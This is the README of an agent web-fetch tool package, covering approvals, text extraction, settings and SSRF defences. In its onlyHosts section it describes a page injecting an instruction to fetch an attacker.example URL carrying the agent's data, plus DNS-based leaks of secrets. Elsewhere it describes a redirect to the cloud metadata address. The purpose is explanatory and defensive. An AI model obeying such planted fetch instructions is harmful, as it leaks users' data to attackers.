# @stratusagent/tool-web

`web.fetch`: retrieve a URL and get back the text a reader would keep. No
browser, no JavaScript, no Chromium — this is what an agent reaches for
twenty times for every once it needs `browser.*`.

## Install and enable

```bash
npm install @stratusagent/tool-web
```

```jsonc
// ~/.stratus/config.json — a trusted config only
{
  "plugins": {
    "@stratusagent/tool-web": { "enabled": true }
  }
}
```

Then the agent's soul decides, per identity:

```markdown
---
id: blair
tools: [web.fetch]
---
```

## Risk model

Under the default `approvals.posture: "open"` a `gated` call runs without asking; the column below is what each mode does with a call that still needs approval, which under `"guarded"` is every uncovered `gated` call.

| Tool | Risk | What approval mode does |
| --- | --- | --- |
| `web.fetch` | `gated` | `interactive` asks at the terminal, `remote` asks in Slack, `headless` refuses. It reaches a service outside Stratus at an address the agent chose, which is the line 03 draws. Judged per site: **Always allow** grants the URL's origin, not every URL, and a redirect to another site is returned as `redirectedTo` instead of followed. |

Every result is labeled `external`: the body and the page-supplied title
are a document somebody else wrote, and the session that read it — and
every fact it remembers afterwards — carries the label
([Memory](../../docs/concepts/memory.md#where-a-fact-came-from)).

Approval decides *whether*; the address policy decides *where*, and it is
not the same question. An approver looking at `https://example.com/report`
has approved that URL — not the redirect it answers with.

A page is read in the character set it is written in, decided as a
browser decides it: a byte order mark, then the `charset` the server sends
with the page, then what the page says in its first kilobyte (for HTML a
`<meta>` charset, then an XML declaration; for XML, such as an RSS or Atom
feed, its XML declaration, `<?xml version="1.0" encoding="ISO-8859-1"?>`),
and otherwise UTF-8. A charset Node can't decode is read as UTF-8.

A page a server sends compressed (`Content-Encoding` gzip, deflate or br,
which some hosts send even when nobody asked) is uncompressed first, and
`maxBytes` holds on both what is downloaded and what it uncompresses to. A
page in any other encoding is refused with an error that names it, rather
than returned as bytes.

A response that isn't text is named rather than returned: a PDF, an image,
a sound, a video or a font, or a body with a NUL in it that the server
doesn't call text (an `application/octet-stream` download, a body with no
type). The result says `binary: true` and what the server called it, and
carries none of the body, with `raw: true` too. A type the server declares
as text (`text/...`, or anything `+xml` or `+json`, such as an SVG) is
read as text.

## What the text leaves out

Scripts, styles, `svg` and `canvas`, frames, navigation, headers, footers,
asides, and forms are dropped whole, and block boundaries become line
breaks. So is what a browser would not show — an element with the
`hidden` attribute (unless its inline `style` sets `display` again) or an
inline `style` of `display: none`, `visibility: hidden`, or
`content-visibility: hidden` (which, like `hidden="until-found"`, hides
nothing on an inline element such as a `span`, as in a browser) — and
what it withholds from a screen reader, `aria-hidden="true"`. That is to match what a reader of the rendered page
gets, not a defense against prompt injection: text hidden by a
stylesheet, a class, or a zero font size still comes through, which is
why every result is labeled `external`. `raw: true` returns the body as
received.

Markup the page ends inside is dropped as a browser drops it, not
returned as text: a tag, comment, script or style that `maxBytes` cut
off, or that never ends. The one exception is a page that leaves `svg`
or `math` for HTML before that point (a `p` inside an `svg`, say). Telling
where that happens means rebuilding the parser's tree, so the page is kept
whole there, script included, rather than risk cutting it short.

Each element is judged where a browser's parser puts it, misnested and
unclosed markup included, so text moved out of a hidden element is kept
and text moved into one is not. An element the page ends inside is open
to the end of it, as in a browser, so a hidden one (or a `template` or
`canvas`) hides the rest of the page: what a page cut short by `maxBytes`
was still hiding stays hidden. The tests hold this to Chromium: some
2,100 pages, hand-written and generated, with what Chromium shows of each
recorded in [`test/rendered-in-chromium.json`](test/rendered-in-chromium.json)
by [`scripts/render-in-chromium.ts`](scripts/render-in-chromium.ts).

Two exceptions are deliberate, and both keep text a browser would not
show. Inside `svg` or `math` the parser can leave for HTML (a `p` inside an
`svg`, say) or read a `title`, `style` or `script` as markup, and this
extraction does not rebuild either; so what is open inside one the page
ends in hides nothing to the end, and once a page has done either, nothing
open at the end does, because a wrong guess there would erase the article
after it. And a hidden `html` or `body` hides nothing, because a
page that hides its whole document until a script runs is showing all of
it — hiding everything hides nothing from a reader that the page shows
anyone else.

## Settings

| Key | Default | What |
| --- | --- | --- |
| `allowedHosts` | none | Hosts exempt from the address check, by name or literal address. The narrow override: one internal service an agent is meant to reach. |
| `allowPrivateAddresses` | `false` | Reach any non-global address. The trusted-workstation posture — it turns the SSRF protection off rather than adjusting it. |
| `onlyHosts` | unset (every public host) | The only hosts `web.fetch` may reach, by name or literal address, or `*.example.com` for every subdomain (the apex is its own entry). Every redirect hop is checked against it, and a refused name is never looked up. `allowedHosts` entries stay reachable. Under `agents`, `["*"]` lifts a list the agent would otherwise inherit. |
| `maxBytes` | `400000` | Stop reading here; the result says `truncated`. A call's own `maxBytes` may ask for less, never more, and under 1 counts as not set. |
| `maxChars` | `40000` | The most text one call returns, and never more than 48 KB of UTF-8, so dense text such as CJK comes back in shorter pages. A longer page comes back with `offset`, `totalChars` and `nextOffset`; calling again with `offset: nextOffset` reads on. `truncated` still means only that `maxBytes` cut the page short. |
| `timeoutMs` | `20000` | Give up on the whole exchange — every redirect hop draws on the one budget. A value above 2147483647 (about 24.8 days, Node's longest timer) counts as that. |
| `maxRedirects` | `5` | Hops to follow before refusing. `0` follows none: the first redirect is refused. |
| `userAgent` | `StratusAgent/0.5 …` | What to send. |

All of them can be set per agent under `agents`, and `allowedHosts` in
particular should be: an exemption written once at the top level is an
exemption every agent gets.

`onlyHosts` is the one setting that narrows rather than widens, and it
answers a different question from the address check. That check keeps an
agent's requests off your machine and network; `onlyHosts` keeps what the
agent has read from leaving it. A page can tell an agent to fetch
`https://attacker.example/?d=<what you showed it>`, and a URL to any public
host carries it — so an agent that reads untrusted pages and holds anything
worth taking should have a list. A name outside it is refused before it is
looked up, because a DNS query for `<secret>.attacker.example` delivers the
secret to that zone's nameserver whether or not anything connects.

## What it refuses, and where

The address policy is `@stratusagent/egress`, **the same module
`@stratusagent/tool-browser` uses** — not a copy of it. A second
implementation would not drift into a style difference; the stale one would
be an SSRF hole. Both packs are tested against the same table of hostile
URLs, which is what fails if the module is ever forked.

- **Schemes**: `http:` and `https:`. `file:`, `data:`, and `javascript:` are
  refused before anything is fetched — this process can read the files a
  `file:` URL names.
- **Addresses**: every non-global address in both families — loopback,
  RFC 1918, carrier-NAT, link-local (where cloud instance metadata lives),
  IPv6 unique-local and link-local, multicast, and the IPv4-mapped, NAT64,
  and 6to4 forms that write the same addresses a different way.
- **Every hop**: redirects are followed one at a time and each one faces the
  policy from scratch, so a public URL that answers `302 Location:
  http://169.254.169.254/` is a refusal rather than a fetch.
- **The connection itself**: the socket's own DNS resolution is the one that
  gets checked. Resolving a name to validate it and letting the client
  resolve it again to connect is DNS rebinding with extra steps.
